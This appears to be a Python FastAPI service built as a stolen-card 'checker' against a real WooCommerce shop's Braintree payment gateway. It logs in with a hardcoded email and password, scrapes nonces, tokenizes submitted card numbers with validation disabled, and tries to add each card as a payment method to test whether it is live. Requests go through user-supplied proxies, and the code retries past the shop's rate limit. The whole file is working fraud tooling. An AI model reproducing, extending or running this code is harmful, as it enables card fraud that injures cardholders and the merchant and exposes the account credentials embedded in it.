import requests
import re
import base64
import json
import uuid
import asyncio
import aiohttp
import time
from fastapi import FastAPI, HTTPException
from fastapi.responses import JSONResponse
from pydantic import BaseModel
from typing import Optional

app = FastAPI()

EMAIL = "getasingh87@gmail.com"
PASSWORD = "Ss@989924"

def h1():
    return {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'cache-control': 'no-cache',
        'upgrade-insecure-requests': '1',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-user': '?1',
        'sec-fetch-dest': 'document',
        'sec-ch-ua': '"Not-A.Brand";v="8", "Chromium";v="147", "Google Chrome";v="147"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'referer': 'https://livresq.com/en/my-account/',
        'accept-language': 'en-US,en;q=0.9',
        'priority': 'u=0, i',
    }

def h2():
    return {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'cache-control': 'no-cache',
        'sec-ch-ua': '"Not-A.Brand";v="8", "Chromium";v="147", "Google Chrome";v="147"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'origin': 'https://livresq.com',
        'upgrade-insecure-requests': '1',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-user': '?1',
        'sec-fetch-dest': 'document',
        'referer': 'https://livresq.com/en/my-account/',
        'accept-language': 'en-US,en;q=0.9',
        'priority': 'u=0, i',
    }

def h3():
    return {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'sec-ch-ua': '"Not-A.Brand";v="8", "Chromium";v="147", "Google Chrome";v="147"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'upgrade-insecure-requests': '1',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-user': '?1',
        'sec-fetch-dest': 'document',
        'referer': 'https://livresq.com/en/my-account/payment-methods/',
        'accept-language': 'en-US,en;q=0.9',
        'priority': 'u=0, i',
    }

def h4():
    return {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'cache-control': 'no-cache',
        'sec-ch-ua': '"Not-A.Brand";v="8", "Chromium";v="147", "Google Chrome";v="147"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'origin': 'https://livresq.com',
        'upgrade-insecure-requests': '1',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-user': '?1',
        'sec-fetch-dest': 'document',
        'referer': 'https://livresq.com/en/my-account/add-payment-method/',
        'accept-language': 'en-US,en;q=0.9',
        'priority': 'u=0, i',
    }

def ajax_h():
    return {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
        'Accept': '*/*',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest',
        'sec-ch-ua': '"Not-A.Brand";v="8", "Chromium";v="147", "Google Chrome";v="147"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'origin': 'https://livresq.com',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        'referer': 'https://livresq.com/en/my-account/add-payment-method/',
        'accept-language': 'en-US,en;q=0.9',
        'priority': 'u=1, i',
    }

def bt_h(fp):
    return {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
        'Content-Type': 'application/json',
        'Authorization': f'Bearer {fp}',
        'Braintree-Version': '2018-05-10',
        'Origin': 'https://assets.braintreegateway.com',
        'Sec-Fetch-Site': 'cross-site',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Dest': 'empty',
        'Referer': 'https://assets.braintreegateway.com/',
        'Accept-Language': 'en-US,en;q=0.9',
    }

def login(proxy_url=None):
    s = requests.Session()
    if proxy_url:
        s.proxies = {"http": proxy_url, "https": proxy_url}
    try:
        r = s.get('https://livresq.com/en/my-account/', headers=h1(), timeout=30)
        n = re.search(r'id="woocommerce-login-nonce"[^>]*value="([^"]+)"', r.text)
        if not n: return None
        d = {
            'username': EMAIL,
            'password': PASSWORD,
            'woocommerce-login-nonce': n.group(1),
            '_wp_http_referer': '/en/contul-meu/',
            'login': 'Log in',
            'trp-form-language': 'en'
        }
        r = s.post('https://livresq.com/en/my-account/', headers=h2(), data=d, timeout=30)
        if 'woocommerce-error' in r.text or not ('logout' in r.text.lower() or 'dashboard' in r.text.lower()):
            return None
        return s
    except:
        return None

def get_nonces(s):
    try:
        r = s.get('https://livresq.com/en/my-account/add-payment-method/', headers=h3(), timeout=30)
        an = re.search(r'name="woocommerce-add-payment-method-nonce"[^>]*value="([^"]+)"', r.text)
        cn = re.search(r'client_token_nonce["\']?\s*:\s*["\']([^"\']+)', r.text)
        if not cn:
            cn = re.search(r'client_token_nonce\\u0022:\\u0022([^"]+)', r.text)
        if not an or not cn: return None, None
        return an.group(1), cn.group(1)
    except:
        return None, None

def get_fp(s, cn):
    if not cn: return None
    d = {'action': 'wc_braintree_credit_card_get_client_token', 'nonce': cn}
    try:
        r = s.post('https://livresq.com/wp-admin/admin-ajax.php', headers=ajax_h(), data=d, timeout=30)
        if r.status_code != 200: return None
        j = r.json()
        dt = base64.b64decode(j['data']).decode('utf-8')
        fp = json.loads(dt).get('authorizationFingerprint')
        return fp
    except:
        return None

async def tok(fp, cc, mm, yy, cv, proxy_url=None):
    async with aiohttp.ClientSession() as ses:
        sid = str(uuid.uuid4())
        q = {
            'clientSdkMetadata': {'source':'client','integration':'custom','sessionId':sid},
            'query': '''mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
                tokenizeCreditCard(input: $input) {
                    token
                }
            }''',
            'variables': {
                'input': {
                    'creditCard': {'number':cc,'expirationMonth':mm,'expirationYear':yy,'cvv':cv},
                    'options': {'validate': False}
                }
            },
            'operationName': 'TokenizeCreditCard'
        }
        try:
            async with ses.post('https://payments.braintree-api.com/graphql', headers=bt_h(fp), json=q, proxy=proxy_url, timeout=30) as resp:
                if resp.status != 200: return None
                res = await resp.json()
                token = res.get('data', {}).get('tokenizeCreditCard', {}).get('token')
                return token
        except:
            return None

def add_pm(s, pt, an):
    for _ in range(4):
        pd = {
            'payment_method': 'braintree_credit_card',
            'wc-braintree-credit-card-card-type': 'visa',
            'wc-braintree-credit-card-3d-secure-enabled': '',
            'wc-braintree-credit-card-3d-secure-verified': '',
            'wc-braintree-credit-card-3d-secure-order-total': '0.00',
            'wc_braintree_credit_card_payment_nonce': pt,
            'wc_braintree_device_data': '',
            'wc-braintree-credit-card-tokenize-payment-method': 'true',
            'woocommerce-add-payment-method-nonce': an,
            '_wp_http_referer': '/en/contul-meu/add-payment-method/',
            'woocommerce_add_payment_method': '1',
            'trp-form-language': 'en'
        }
        try:
            r = s.post('https://livresq.com/en/my-account/add-payment-method/', headers=h4(), data=pd, timeout=30)
            if 'You cannot add a new payment method so soon' in r.text:
                time.sleep(15)
                continue
            em = re.search(r'<ul class="woocommerce-error"[^>]*>.*?<li>(.*?)</li>', r.text, re.DOTALL)
            if em:
                et = re.sub(r'\s+', ' ', em.group(1).strip())
                et = re.sub(r'&nbsp;', ' ', et)
                return False, et
            if any(x in r.text for x in ['Nice!', 'AVS', 'avs', 'payment method was added', 'successfully added']):
                return True, "APPROVED"
            sm = re.search(r'<div class="woocommerce-message"[^>]*>(.*?)</div>', r.text, re.DOTALL)
            if sm:
                st = re.sub(r'<[^>]+>', '', sm.group(1).strip())
                st = re.sub(r'\s+', ' ', st)
                return True, st
            time.sleep(15)
        except:
            return False, "REQUEST FAILED"
    return False, "UNKNOWN"

async def proc(s, cc, mm, yy, cv, proxy_url=None):
    an, cn = get_nonces(s)
    if not an or not cn: return False, "NONCES FAILED"
    fp = get_fp(s, cn)
    if not fp: return False, "FINGERPRINT FAILED"
    pt = await tok(fp, cc, mm, yy, cv, proxy_url)
    if not pt: return False, "TOKENIZE FAILED"
    return add_pm(s, pt, an)

@app.get("/{card_data}/{proxy_data}")
async def check_card_url(card_data: str, proxy_data: str):
    start_time = time.time()
    
    # Parse card data: CC|MM|YY|CVV
    parts = card_data.split('|')
    if len(parts) != 4:
        return JSONResponse(
            content={"Response": "INVALID FORMAT", "CC": card_data, "Gate": "BRAINTREE AUTH", "Approved": "False", "Time": "0s"},
            indent=4
        )
    cc, mes, ano, cvv = [p.strip() for p in parts]
    
    # Parse proxy data: host:port:user:pass
    proxy_parts = proxy_data.split(':')
    proxy_url = None
    if len(proxy_parts) == 4:
        host, port, user, password = proxy_parts
        proxy_url = f"http://{user}:{password}@{host}:{port}"
    elif len(proxy_parts) == 2:
        host, port = proxy_parts
        proxy_url = f"http://{host}:{port}"
    else:
        return JSONResponse(
            content={"Response": "INVALID PROXY", "CC": card_data, "Gate": "BRAINTREE AUTH", "Approved": "False", "Time": "0s"},
            indent=4
        )

    s = login(proxy_url)
    if not s:
        elapsed = round(time.time() - start_time, 1)
        return JSONResponse(
            content={"Response": "LOGIN FAILED", "CC": card_data, "Gate": "BRAINTREE AUTH", "Approved": "False", "Time": f"{elapsed}s"},
            indent=4
        )
        
    ok, msg = await proc(s, cc, mes, ano, cvv, proxy_url)
    elapsed = round(time.time() - start_time, 1)
    
    return JSONResponse(
        content={
            "Response": msg.upper(),
            "CC": card_data,
            "Gate": "BRAINTREE AUTH",
            "Approved": str(ok),
            "Time": f"{elapsed}s"
        },
        indent=4
    )

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
